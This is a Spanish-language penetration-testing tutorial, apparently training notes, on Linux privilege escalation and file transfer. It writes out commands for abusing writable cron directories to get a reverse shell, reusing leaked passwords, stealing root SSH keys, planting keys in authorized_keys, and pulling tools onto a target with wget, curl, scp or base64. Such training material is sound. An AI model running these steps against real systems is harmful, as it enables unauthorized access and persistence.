![image](https://user-images.githubusercontent.com/115948997/226427093-1ddeab02-7085-4f36-aba5-8014e5bfe7ff.png)

### Tareas programadas

Tanto en Linux como en Windows, hay métodos para que los scripts se ejecuten a intervalos específicos de tiempo para llevar a cabo una tarea, por ejemplo un análisis antivirus que se ejecuta cada hora o un script de copia de seguridad que se ejecuta cada 30 minutos. Normalmente hay dos formas de aprovechar las tareas programadas (Windows) o los trabajos cron (Linux) para escalar nuestros privilegios:

1. Agregar nuevas tareas programadas/trabajos cron
2. Engañarlos para ejecutar un software malicioso

La forma más fácil es comprobar si se nos permite añadir nuevas tareas programadas. En Linux, una forma común de mantener tareas programadas es a través de la utilidad Cron Jobs, existen directorios específicos que podemos utilizar para agregar nuevos trabajos de cron si tenemos los permisos de escritura sobre ellos. 

Estos incluyen:
* /etc/crontab
* /etc/cron. d
* /var/spool/cron/crontabs/root

Si podemos escribir en un directorio que es llamado mediante un proceso cron, podemos escribir un script bash con un comando de shell inversa, que debería enviarnos esta shell al momento de ejecutar el proceso cron.

### Credenciales Expuestas

A continuación, podemos buscar archivos que podamos leer y ver si contienen credenciales expuestas, esto es muy común en los archivos de configuración, archivos de registro y archivos de historial de usuario (bash_history en Linux y PSReadLine en Windows). 

Los scripts de enumeración que discutimos al principio generalmente buscan posibles contraseñas en archivos y nos las proporcionan, como a continuación:

![image](https://user-images.githubusercontent.com/115948997/226429474-ee843757-c7a3-43e5-859e-3dd23082667f.png)

Como podemos ver, la contraseña de la base de datos 'password123' está expuesta, lo que nos permitiría iniciar sesión en las bases de datos mysql locales y buscar información interesante, También podemos verificar la reutilización de contraseñas, ya que el usuario del sistema puede haber utilizado su contraseña para las bases de datos para su cuenta personal, lo que puede permitirnos usar la misma contraseña para cambiar a ese usuario, de la siguiente manera:

`$> su -`

![image](https://user-images.githubusercontent.com/115948997/226429737-6da12f24-82ae-4e47-b7f5-67b341f46477.png)

También podemos usar estas credenciales reutilizadas  para entrar por ssh en el servidor como ese usuario, lo que nos lleva al siguiente tema.

### Claves SSH

Finalmente, discutamos las claves SSH, Si durante un ejercicio nos damos cuenta de que tenemos acceso de lectura sobre el directorio /.ssh/ para un usuario específico, podemos leer sus claves ssh privadas que se encuentran en /home/user/.ssh/id_rsa o /root/.ssh/id_rsa, y utilizarlo para iniciar sesión en el servidor. 

Si podemos leer el /root/.ssh/ y puede leer el archivo id_rsa, podemos copiarlo en nuestra máquina y usar el parametro -i para iniciar sesión usando este archivo:

`$> nano id_rsa `

`$> chmod 600 id_rsa`

`$> ssh [user]@[ip] -i id_rsa`

![image](https://user-images.githubusercontent.com/115948997/226434877-e005a2e1-6e9d-41b5-967e-3f3fd39301ef.png)

**Nota: Tenga en cuenta que utilizamos el comando 'chmod 600 id_rsa' en la clave después de crearla en nuestro equipo para cambiar los permisos del archivo para que sean más restrictivos. Si las claves ssh tienen permisos laxos, es decir, quizás leídas por otras personas, el servidor ssh les impediría trabajar.**

Si nos encontramos con acceso de escritura a un directorio users/.ssh/ , podemos colocar nuestra clave pública en el directorio ssh del usuario en /home/user/.ssh/authorized_keys. 
Esta técnica se utiliza generalmente para obtener acceso ssh después de obtener un shell como ese usuario, la configuración actual de SSH no aceptará claves escritas por otros usuarios, por lo que solo funcionará si ya hemos ganado control sobre ese usuario. 

Primero debemos crear una nueva clave con ssh-keygen y el indicador -f para especificar el archivo de salida:

`$> ssh-keygen -f key`

![image](https://user-images.githubusercontent.com/115948997/226436051-ab2b6e74-e556-4d3f-bba7-8aec9ab1f4a9.png)

Esto nos dará dos archivos: key (que usaremos con ssh -i) y key.pub, que copiaremos en la máquina remota. Vamos a copiar key.pub, luego en la máquina remota, lo agregaremos a /root/. ssh/authorized_keys:

![image](https://user-images.githubusercontent.com/115948997/226436383-dcb0b160-65fe-4b48-bccb-842a6f9c0536.png)

Ahora, el servidor remoto debería permitirnos iniciar sesión como ese usuario usando nuestra clave privada:

`$> ssh user@[ip] -i key `

![image](https://user-images.githubusercontent.com/115948997/226436465-7901c362-1e02-454b-a7d4-406469bbd94d.png)

Como podemos ver, ahora estamos conectados mediante ssh como usuario root.

# Transferencia de Archivos.

Durante cualquier ejercicio de prueba de penetración, es probable que necesitemos transferir archivos al servidor remoto, como scripts o exploits de enumeración, o transferir datos a nuestro host de ataque. 

Mientras que herramientas como Metasploit con un shell Meterpreter nos permiten usar el comando Upload para subir un archivo, necesitamos aprender métodos para transferir archivos con una shell inversa estándar.

### Usando Wget

Hay muchos métodos para lograr esto, uno de ellos es ejecutar un servidor HTTP Python en nuestro equipo y luego usar wget o cURL para descargar el archivo en el host remoto. 

Primero, debemos entrar en el directorio que contiene el archivo que necesitamos transferir y ejecutamos un servidor HTTP Python en él:

`$> python3 -m http.server 8000`

![image](https://user-images.githubusercontent.com/115948997/226440570-14ee3d89-0eee-445b-9a96-3d6b3d587c0d.png)

Ahora que hemos configurado un servidor de escucha en nuestra máquina, podemos descargar el archivo en el host remoto en el que tenemos la ejecución de código utilizando el comando Wget:

`wget http://[ip-local]:8000/archivo.txt`

![image](https://user-images.githubusercontent.com/115948997/226440643-82f48f12-2f32-4fb0-b753-353197a0e698.png)

**Nota: Tenga en cuenta que utilizamos nuestra IP 10.10.14.1 y el puerto de nuestro servidor Python se ejecuta en 8000. Si el servidor remoto no tiene wget, podemos usar cURL para descargar el archivo**

$> curl http://[ip-local]:[puerto]/nombreArchivo.txt -o nombreArchivo.txt

![image](https://user-images.githubusercontent.com/115948997/226446665-61e16e55-fc50-4889-81c2-74e0013cc9fe.png)

### Usando SCP 

Otro método para transferir archivos sería usando scp, dado que hemos obtenido credenciales de usuario ssh en el host remoto. Podemos hacer lo siguiente:

$> scp [archivo.txt] [userSSH]@[ip]:/home/archivo.txt

Tenga en cuenta que especificamos el nombre del archivo local después de scp, y el directorio remoto se guardará después de los ':' .

![image](https://user-images.githubusercontent.com/115948997/226447230-da3542a4-6eab-4ba0-9f54-44a2c42e09dd.png)

### Usando Base64

En algunos casos, es posible que no podamos transferir el archivo, en el caso de que el host remoto pueda tener protecciones de firewall que nos impiden descargar un archivo de nuestra máquina. 

En este tipo de situaciones, podemos usar un truco simple para base64 codificar el archivo en formato base64, y luego podemos pegar la cadena base64 en el servidor remoto y decodificarla. 

Por ejemplo, si queremos transferir un archivo binario llamado shell, podemos codificarlo de la siguiente manera:

`$> base64 [archivo.txt] -w 0`

![image](https://user-images.githubusercontent.com/115948997/226448189-3e94c180-9c6f-43de-a170-1791e4299211.png)

Una vez que tengamos nuestra cadena codificada podemos enviarla a nuestro objetivo y decodificarla usando su terminal y el comando: 

`$> base64 -d`

![image](https://user-images.githubusercontent.com/115948997/226452191-9290d047-c7e8-41a5-bdee-2ffd5c0517f0.png)

### Validación de transferencias. 

